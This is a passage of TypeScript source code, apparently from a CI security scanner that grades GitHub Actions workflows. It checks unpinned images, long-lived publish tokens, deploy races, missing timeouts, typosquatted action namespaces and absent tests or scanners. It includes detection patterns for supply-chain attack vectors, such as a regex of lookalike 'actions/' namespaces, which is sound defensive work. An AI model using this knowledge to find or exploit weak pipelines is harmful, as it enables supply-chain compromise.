      : `${quote(httpUrls.map((f) => name(f.path)))} reference a plaintext http:// URL. Anything fetched over HTTP ` +
        "during a build can be replaced in transit by whoever controls the network path, and a build tool or " +
        "dependency substituted this way runs with the pipeline's full privileges.",
  );

  // ── 16. Unpinned container images ──────────────────────────────────────────
  const imageRefs: string[] = [];
  for (const f of parsed) {
    const lines = f.body.split("\n");
    for (let i = 0; i < lines.length; i++) {
      const m = /^(\s*)image:\s*["']?([^"'\s]+)["']?\s*$/.exec(lines[i]);
      if (!m) continue;
      const ref = m[2].replace(/^\[(.*)\]$/, "$1");
      // The runner pulls container:/services: images. Under `with:` (an action or
      // reusable-workflow input) or `matrix:`, the key may instead name the image this
      // workflow BUILDS, but only a bare name is ambiguous. A ref with a tag, registry
      // path or digest (alpine:3, ghcr.io/x/y) is what docker-run-style actions and
      // `container: ${{ matrix.image }}` pull, so it stays graded.
      let parent = "";
      let parentIdx = -1;
      for (let j = i - 1; j >= 0; j--) {
        const cur = lines[j];
        if (cur.trim() === "") continue;
        if (cur.length - cur.trimStart().length < m[1].length) {
          parent = cur.trim();
          parentIdx = j;
          break;
        }
      }
      // A bare name is still graded when the context shows it is PULLED: a matrix
      // value that a job uses as its container/image, or a `with:` input to a step
      // whose action does not build or push images (docker-run-style actions pull a
      // bare `alpine`, which resolves to the mutable :latest).
      const bare = !/[:/@]/.test(ref);
      if (bare && /^(-\s*)?matrix:/.test(parent)) {
        if (!/(?:(?:container|image):\s*|docker\s+(?:run|pull|create)\b[^\n]*)\$\{\{\s*matrix\.image\s*\}\}/.test(f.body)) continue;
      } else if (bare && /^(-\s*)?with:/.test(parent)) {
        const withIndent = lines[parentIdx].length - lines[parentIdx].trimStart().length;
        const usesOf = (line: string) => /^\s*(?:-\s*)?uses:\s*["']?([^"'\s]+)/.exec(line)?.[1] ?? "";
        const indentOf = (line: string) => line.length - line.trimStart().length;
        let stepUses = usesOf(lines[parentIdx]);
        // Siblings of `with:` (same indent) above it, up to the `- ` line that opens
        // the step; then siblings below it, up to the next step or a dedent.
        for (let j = parentIdx - 1; !stepUses && j >= 0 && j >= parentIdx - 60; j--) {
          const cur = lines[j];
          if (cur.trim() === "") continue;
          const indent = indentOf(cur);
          if (indent > withIndent) continue;
          stepUses = usesOf(cur);
          if (indent < withIndent) break;
        }
        for (let j = parentIdx + 1; !stepUses && j < lines.length && j <= parentIdx + 60; j++) {
          const cur = lines[j];
          if (cur.trim() === "") continue;
          const indent = indentOf(cur);
          if (indent > withIndent) continue;
          if (indent < withIndent) break;
          stepUses = usesOf(cur);
        }
        if (!stepUses || /build|push|buildah|kaniko|metadata|registry|publish|ko-build|login/i.test(stepUses)) continue;
      }
      if (!/@sha256:[0-9a-f]{64}/i.test(ref)) imageRefs.push(ref);
    }
  }
  add(
    "ci_unpinned_images",
    "Container images used by jobs are digest-pinned",
    imageRefs.length === 0 ? "SKIPPED" : "WARN",
    imageRefs.length === 0
      ? "No workflow declares a job container or service image, so there is no image reference to pin."
      : `${quote([...new Set(imageRefs)])} are referenced by tag rather than by digest. A tag can be repointed at ` +
        "different content by whoever publishes it, so the image your pipeline builds and tests in is not " +
        "reproducible and can change without any commit here. Pin with `image@sha256:…`.",
  );

  // ── 17. Trusted publishing ─────────────────────────────────────────────────
  const publishes = parsed.filter((f) =>
    /npm\s+publish|pypi|twine\s+upload|gem\s+push|cargo\s+publish/i.test(f.body),
  );
  const usesOidc = publishes.filter((f) => /id-token:\s*write|trusted[_-]publish/i.test(f.body));
  add(
    "ci_trusted_publishing",
    "Package publishing uses short-lived OIDC rather than a long-lived token",
    publishes.length === 0
      ? "SKIPPED"
      : usesOidc.length === publishes.length
        ? "PASS"
        : "WARN",
    publishes.length === 0
      ? "No workflow publishes a package to a public registry, so there is no publishing credential to harden."
      : usesOidc.length === publishes.length
        ? "Publishing requests an OIDC id-token, so the registry verifies the workflow's identity directly and no " +
          "long-lived publish token needs to exist."
        : `${quote(publishes.filter((f) => !/id-token:\s*write/i.test(f.body)).map((f) => name(f.path)))} publish ` +
          "using a stored registry token. A long-lived token is the single most valuable secret in a package " +
          "repository — it is what was stolen in the Nx compromise — and it stays valid until someone notices. npm, " +
          "PyPI, RubyGems and crates.io all now support trusted publishing, which mints a credential per run.",
  );

  // ── 18. Concurrency control ────────────────────────────────────────────────
  // A release/publish workflow that only a tag push, a published release, a schedule
  // or a manual dispatch can start builds per-version artefacts. Merges cannot start
  // it, so it is not graded unless it deploys to an environment. Workflows named
  // "deploy" or using `environment:` are always graded: two dispatches or two tags
  // race the same way two merges do. Triggers are read from the `on:` block only,
  // because `tags:` is also a common docker/metadata-action input. Unparsed triggers
  // stay in.
  const onBlock = (body: string): string => {
    const lines = body.split("\n");
    const start = lines.findIndex((l) => /^on:\s*$/.test(l));
    if (start < 0) return "";
    const out: string[] = [];
    for (let j = start + 1; j < lines.length; j++) {
      const cur = lines[j];
      if (cur.trim() !== "" && !/^\s/.test(cur)) break;
      out.push(cur);
    }
    return out.join("\n");
  };
  const tagOnlyPush = (body: string) => {
    const on = onBlock(body);
    return /^\s+tags:/m.test(on) && !/^\s+branches(-ignore)?:/m.test(on);
  };
  const branchStartable = (f: (typeof parsed)[number]) =>
    f.triggers.length === 0 ||
    f.triggers.some(
      (t) =>
        t !== "schedule" && t !== "workflow_dispatch" && t !== "release" && !(t === "push" && tagOnlyPush(f.body)),
    );
  const deployWorkflows = parsed.filter(
    (f) =>
      /deploy/i.test(name(f.path)) ||
      /environment:/m.test(f.body) ||
      (/release|publish/i.test(name(f.path)) && branchStartable(f)),
  );
  const withConcurrency = deployWorkflows.filter((f) => /^\s*concurrency:/m.test(f.body));
  add(
    "ci_deploy_concurrency",
    "Deployment workflows cannot run twice at once",
    deployWorkflows.length === 0
      ? "SKIPPED"
      : withConcurrency.length === deployWorkflows.length
        ? "PASS"
        : "WARN",
    deployWorkflows.length === 0
      ? "No deployment or release workflow was identified, so there is no concurrency requirement to check."
      : withConcurrency.length === deployWorkflows.length
        ? "Deployment workflows declare a concurrency group, so two pushes in quick succession cannot deploy over " +
          "each other."
        : `${quote(deployWorkflows.filter((f) => !/^\s*concurrency:/m.test(f.body)).map((f) => name(f.path)))} deploy ` +
          "without a concurrency group. Two merges a minute apart start two deployments that race; the one that " +
          "finishes second wins regardless of which commit is newer, so a rollback can be silently overwritten by " +
          "the deploy it was rolling back.",
  );

  // ── 19. Job timeouts ───────────────────────────────────────────────────────
  const withTimeout = parsed.filter((f) => /timeout-minutes:/m.test(f.body));
  add(
    "ci_job_timeouts",
    "Jobs declare a timeout",
    withTimeout.length === parsed.length ? "PASS" : "WARN",
    withTimeout.length === parsed.length
      ? "Every workflow sets timeout-minutes, so a hung job fails rather than occupying a runner until the six-hour " +
        "platform limit."
      : `${parsed.length - withTimeout.length} of ${parsed.length} workflows set no timeout-minutes. The default is ` +
        "360 minutes, so a job that hangs — waiting on a prompt, a network call with no timeout, a flaky test that " +
        "never returns — burns six hours of runner time before failing, and on a private repository that is billed.",
  );

  // ── 20. Typosquatted action namespaces ─────────────────────────────────────
  const TYPOSQUATS = /^(action|actons|actiosn|githubactions|github-actions)\//i;
  const squatted = thirdParty.filter((u) => TYPOSQUATS.test(u.ref));
  add(
    "ci_action_typosquat",
    "No action is referenced from a lookalike namespace",
    squatted.length === 0 ? "PASS" : "FAIL",
    squatted.length === 0
      ? "No workflow references a namespace that imitates GitHub's official `actions/` organisation."
      : `${quote([...new Set(squatted.map((u) => u.ref))])} sit in a namespace that imitates the official ` +
        "`actions/` organisation. Confirm the owner is who you think it is — a one-character difference in an " +
        "organisation name is the cheapest way to get code into thousands of pipelines.",
  );

  // ── 21-26. Pipeline quality, not security ──────────────────────────────────
  const ciRuns = parsed.flatMap((f) => f.runs).join("\n");
  // `npm test` / `yarn lint` delegate to package.json scripts, so the command that
  // actually runs (xo, eslint, vitest…) lives there, not in the workflow. Append the
  // body of every script a workflow really invokes. Without `run`, npm only runs a
  // script for test/start/stop/restart: `npm ci`, `npm install` and `npm publish` are
  // built-ins even when package.json has a script of that name. yarn/pnpm fall through
  // to a script unless the word is a built-in, and `bun test`/`bun build` are bun's own.
  let pkgScripts: Record<string, unknown> = {};
  try {
    const pkg = snapshot.files.get("package.json");
    if (pkg) pkgScripts = (JSON.parse(pkg) as { scripts?: Record<string, unknown> }).scripts ?? {};
  } catch {
    pkgScripts = {};
  }
  const PM_BUILTINS = new Set([
    "install", "i", "ci", "add", "remove", "rm", "publish", "audit", "pack", "link", "unlink", "exec",
    "dlx", "x", "create", "init", "why", "info", "upgrade", "up", "update", "version", "config", "cache",
    "rebuild", "outdated", "list", "ls", "login", "logout", "global", "import", "prune", "dedupe", "patch",
    "set", "plugin", "workspace", "workspaces", "bin", "node",
  ]);
  const invokedScripts = [...ciRuns.matchAll(/\b(npm|yarn|pnpm|bun)\s+(run\s+)?([\w:.-]+)/g)]
    .map(([, pm, run, word]) => {
      const script = word === "t" ? "test" : word;
      if (run) return pkgScripts[script];
      if (pm === "npm") return /^(test|start|stop|restart)$/.test(script) ? pkgScripts[script] : undefined;
      if (pm === "bun" && (script === "test" || script === "build")) return undefined;
      return PM_BUILTINS.has(script) ? undefined : pkgScripts[script];
    })
    .filter((s): s is string => typeof s === "string");
  const allRuns = [ciRuns, ...invokedScripts].join("\n");
  const allBodies = parsed.map((f) => f.body).join("\n");

  // What each step really runs, scripts included (ci-commands.ts). Switched-off jobs are left out.
  const live = parsed.map((f) => ({ ...f, text: withoutOffJobs(f.text) }));
  const use = readWorkflows(live, snapshot);
  const elsewhere = otherCi(snapshot);
  const unread = [...use.unread, ...(elsewhere?.unread ?? [])];
  addUse(add, "ci_runs_tests", "CI runs the test suite", TESTS_COPY, use.tests ?? elsewhere?.use.tests ?? null, unread);
  addUse(add, "ci_runs_lint", "CI runs a linter", LINT_COPY, use.lint ?? elsewhere?.use.lint ?? null, unread);

  const runsTypecheck = /\b(tsc\b|tsc\s+--noEmit|mypy|pyright|flow\s+check|(?:dart|flutter)\s+analyze|go\s+vet)/i.test(allRuns);
  add(
    "ci_runs_typecheck",
    "CI type-checks the project",
    runsTypecheck ? "PASS" : "SKIPPED",
    runsTypecheck
      ? "A workflow step runs a type checker."
      : "No type-checking step was found. This is only meaningful for a typed codebase, so it is reported as not " +
        "established rather than as a failure — an untyped JavaScript, Ruby or PHP project has nothing to check.",
    runsTypecheck
      ? undefined
      : { confidenceReason: "No type checker was found; only meaningful for a typed codebase." },
  );

  // A matrix answers "does this work on versions other people run?". An application its owner
  // deploys runs on one version, chosen by them. Both signs are needed: a private package AND
  // something that deploys it.
  const rootPackage = snapshot.files.get("package.json") ?? "";
  const deployedApp =
    /"private"\s*:\s*true/.test(rootPackage) &&
    !/"(?:bin|workspaces)"\s*:/.test(rootPackage) &&
    snapshot.paths.some((p) => /^(?:Dockerfile[\w.-]*|(?:docker-)?compose[\w.-]*\.ya?ml|vercel\.json|netlify\.toml|fly\.toml|render\.ya?ml|railway\.(?:json|toml)|Procfile|app\.ya?ml|wrangler\.(?:toml|jsonc?))$/i.test(p));
  const hasMatrix = /^\s*(strategy:|matrix:)/m.test(allBodies);
  add(
    "ci_build_matrix",
    "CI tests against more than one environment",
    hasMatrix ? "PASS" : deployedApp ? "SKIPPED" : "WARN",
    hasMatrix
      ? "A workflow uses a build matrix, so the project is verified against more than one runtime version or " +
        "operating system."
      : deployedApp
      ? "This is an application you deploy yourself (its package.json is private and the repository holds a Dockerfile " +
        "or hosting configuration), so testing the one version it runs on is enough."
      : "No workflow declares a matrix. The project is verified on exactly one runtime version and one OS, so a " +
        "break on the Node, Python or OS version your users actually run is invisible until they hit it.",
  );

  // Many setup actions cache with an input, and some with none at all (ci-commands.ts).
  const rootManifest = snapshot.files.get("package.json") ?? null;
  const cachesDeps = live.some((f) =>
    ciSteps(f.text).some((step) => stepCaches(step, step.uses ? actionMajor(step.uses, files.find((x) => x.path === f.path)!.text) : null, rootManifest)),
  );
  // A workflow in another repository may do the caching: that is not ours to deny.
  const calledElsewhere = use.unread.filter((u) => /\.ya?ml(?:@|$)/.test(u));
  add(
    "ci_dependency_cache",
    "CI caches dependencies between runs",
    cachesDeps ? "PASS" : calledElsewhere.length > 0 ? "INCONCLUSIVE" : "WARN",
    cachesDeps
      ? "Dependency caching is configured, so builds do not re-download the full dependency tree on every run."
      : calledElsewhere.length > 0
      ? `No cache is set up in the workflows read, but some of the work is done by ${quote(calledElsewhere)}, which Pulse has not read.`
      : "No dependency cache is configured. Every run re-resolves and re-downloads the whole tree, which is slower, " +
        "more expensive on private repositories, and fails whenever the upstream registry has a bad minute.",
    !cachesDeps && calledElsewhere.length > 0 ? { confidence: "LOW", confidenceReason: "Part of the pipeline was not read." } : undefined,
  );

  const scansDeps = /dependency-review-action|codeql-action|snyk|trivy|npm\s+audit|yarn\s+(npm\s+)?audit|pip-audit|osv-scanner|semgrep|gitleaks|trufflehog|zizmor|cargo[\s-]audit|govulncheck|bundler?[\s-]audit|brakeman|grype|scorecard-action/i.test(
    allBodies,
  );
  add(
    "ci_security_scanning",
    "CI runs a security or dependency scan",
    scansDeps ? "PASS" : "WARN",
    scansDeps
      ? "A workflow runs a recognised security scanner (code analysis, dependency review, or secret detection)."
      : "No workflow runs a security or dependency scan. Adding one is close to free — GitHub's own dependency-review " +
        "and CodeQL actions run on the free tier for public repositories — and it is the cheapest place to catch a " +
        "vulnerable transitive dependency or a committed credential.",
  );

  return checks;
}

type AddCheck = (
  checkKey: string,
  label: string,
  status: PulseScanCheckInput["status"],
  detail: string,
  extra?: Partial<PulseScanCheckInput>,
) => void;

const TESTS_COPY = {
  yes: "A CI step runs the project's tests, so a change that breaks them is caught before merge.",
  no: "No workflow step runs a recognised test command. CI that builds but never tests confirms the code compiles " +
    "and nothing else — the failure it is least likely to catch is the one that reaches users.",
  what: "test command",
};
const LINT_COPY = {
  yes: "A CI step runs a linter, so style and correctness rules are enforced automatically rather than in review.",
  no: "No workflow step runs a recognised linter. A linter configured in the repository but never run in CI is " +
    "advisory only — it catches nothing that a contributor chooses not to run locally.",
  what: "linter",
};

/** Found, not found, or handed to something Pulse has not read. */
function addUse(add: AddCheck, key: string, label: string, copy: typeof TESTS_COPY, found: string | null, unread: string[]): void {
  if (found) add(key, label, "PASS", copy.yes, { evidence: found });
  else if (unread.length > 0) {
    add(
      key,
      label,
      "INCONCLUSIVE",
      `No ${copy.what} was seen in the CI files read, but part of the pipeline is somewhere Pulse has not read: ` +
        `${quote(unread)}. It may run there, so this is not established.`,
      { confidence: "LOW", confidenceReason: "Part of the pipeline was not read." },
    );
  } else add(key, label, "WARN", copy.no);
}

/** The project's CI outside GitHub Actions: what could be read of it, and what it leaves open. */
function otherCi(snapshot: RepoSnapshot): { use: Pick<CiUse, "tests" | "lint">; unread: string[] } | null {
  const defs: CiDefinition[] = ciDefinitions(snapshot.paths).filter((d) => d.system !== "GitHub Actions");
  if (defs.length === 0) return null;
  const read = defs.flatMap((d) => (snapshot.files.has(d.path) && d.system !== "Xcode Cloud" ? [{ path: d.path, text: snapshot.files.get(d.path)! }] : []));
  // These systems keep jobs in included files, orbs or a dashboard, so reading the file is never the whole answer.
  const unread = [...new Set(defs.map((d) => (d.system === "Xcode Cloud" ? "Xcode Cloud (its workflow is kept in App Store Connect)" : `${d.system} (${d.path})`)))];
  return { use: readOtherCi(read, snapshot), unread };
}

/** The workflow without jobs whose `if:` is simply false: switched off, not running. */
function withoutOffJobs(text: string): string {
  let rest = stripYamlComments(text);
  for (const j of workflowJobs(text)) if (NEVER.test(j.condition.trim()) && j.body.trim() !== "") rest = rest.replace(j.body, () => "");
  return rest;
}

/**
 * Every check this family can emit, as (key, label).
 *
 * Exists so the no-workflows path can emit the full set as SKIPPED rather than
 * emitting nothing: a repo with no CI must produce the same check keys as one with
 * CI, or the report silently shrinks and the reader cannot tell the difference
 * between "not applicable" and "not looked at".
 *
 * ⚠️ Kept in sync with evaluateCiWorkflowChecks by a unit test that runs the family
 * over a populated snapshot and asserts the emitted keys match this list exactly.
 */
const CI_CHECK_CATALOGUE: [string, string][] = [
  ["ci_dangerous_triggers", "No workflow runs fork code with the repository's secrets"],
  ["ci_template_injection", "Attacker-controlled text is never interpolated into a shell script"],
  ["ci_privileged_injection", "No privileged trigger is combined with an injectable expression"],
  ["ci_actions_sha_pinned", "Third-party actions are pinned to a commit SHA"],
  ["ci_actions_branch_ref", "No action is pulled from a moving branch"],
  ["ci_token_permissions", "Workflows declare least-privilege token permissions"],
  ["ci_secrets_inherit", "Reusable workflows receive named secrets, not the whole set"],
  ["ci_secrets_serialised", "The secrets context is never serialised wholesale"],
  ["ci_persist_credentials", "Checkout does not leave a usable token on disk"],
  ["ci_self_hosted_runner", "Self-hosted runners are not exposed to fork pull requests"],
  ["ci_unsecure_commands", "The deprecated set-env command interface is not re-enabled"],
  ["ci_github_env_untrusted", "GITHUB_ENV is not written from attacker-controlled values"],
  ["ci_bot_condition", "Privileged steps are not gated on a spoofable actor name"],
  ["ci_hardcoded_credentials", "No workflow carries a literal username or password"],
  ["ci_plaintext_downloads", "Build steps do not fetch over plain HTTP"],
  ["ci_unpinned_images", "Container images used by jobs are digest-pinned"],
  ["ci_trusted_publishing", "Package publishing uses short-lived OIDC rather than a long-lived token"],
  ["ci_deploy_concurrency", "Deployment workflows cannot run twice at once"],
  ["ci_job_timeouts", "Jobs declare a timeout"],
  ["ci_action_typosquat", "No action is referenced from a lookalike namespace"],
  ["ci_runs_tests", "CI runs the test suite"],
  ["ci_runs_lint", "CI runs a linter"],
  ["ci_runs_typecheck", "CI type-checks the project"],
  ["ci_build_matrix", "CI tests against more than one environment"],
  ["ci_dependency_cache", "CI caches dependencies between runs"],
  ["ci_security_scanning", "CI runs a security or dependency scan"],
];

/** The catalogue, for the registry reconcile test and the coverage counter. */
export const CI_CHECK_KEYS: string[] = CI_CHECK_CATALOGUE.map(([key]) => key);
